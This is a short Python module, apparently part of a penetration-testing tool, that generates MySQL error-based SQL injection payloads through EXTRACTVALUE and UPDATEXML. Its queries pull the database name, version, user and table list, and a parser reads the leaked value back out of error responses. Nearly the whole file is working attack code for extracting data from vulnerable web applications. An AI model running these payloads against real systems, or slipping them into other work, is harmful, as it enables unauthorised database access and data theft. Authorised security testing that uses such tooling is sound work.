"""Opt-in post-confirmation extraction helpers.

MySQL error-based extraction via EXTRACTVALUE/UPDATEXML (hunt-sqli): a
deliberately malformed XPath argument makes the DB error message echo the
evaluated subquery result.
"""
from __future__ import annotations

import re

MYSQL_EXTRACT_QUERIES: list[tuple[str, str]] = [
    ("database()", "SELECT database()"),
    ("version()", "SELECT version()"),
    ("user()", "SELECT user()"),
    ("tables", "SELECT GROUP_CONCAT(table_name) FROM "
               "information_schema.tables WHERE table_schema=database()"),
]


def extractvalue_payload(prefix: str, quote: str, query: str) -> str:
    return f"{prefix}{quote} AND EXTRACTVALUE(1, CONCAT(0x7e, ({query})))-- -"


def updatexml_payload(prefix: str, quote: str, query: str) -> str:
    return f"{prefix}{quote} AND UPDATEXML(1, CONCAT(0x7e, ({query})), 1)-- -"


_EXTRA_RE = re.compile(r"~([^'\"\n\r<]+)")


def parse_extractvalue(body: str) -> str | None:
    """Pull the value echoed after the '~' marker in a MySQL XPath error."""
    m = _EXTRA_RE.search(body or "")
    if m:
        return m.group(1).strip()
    return None
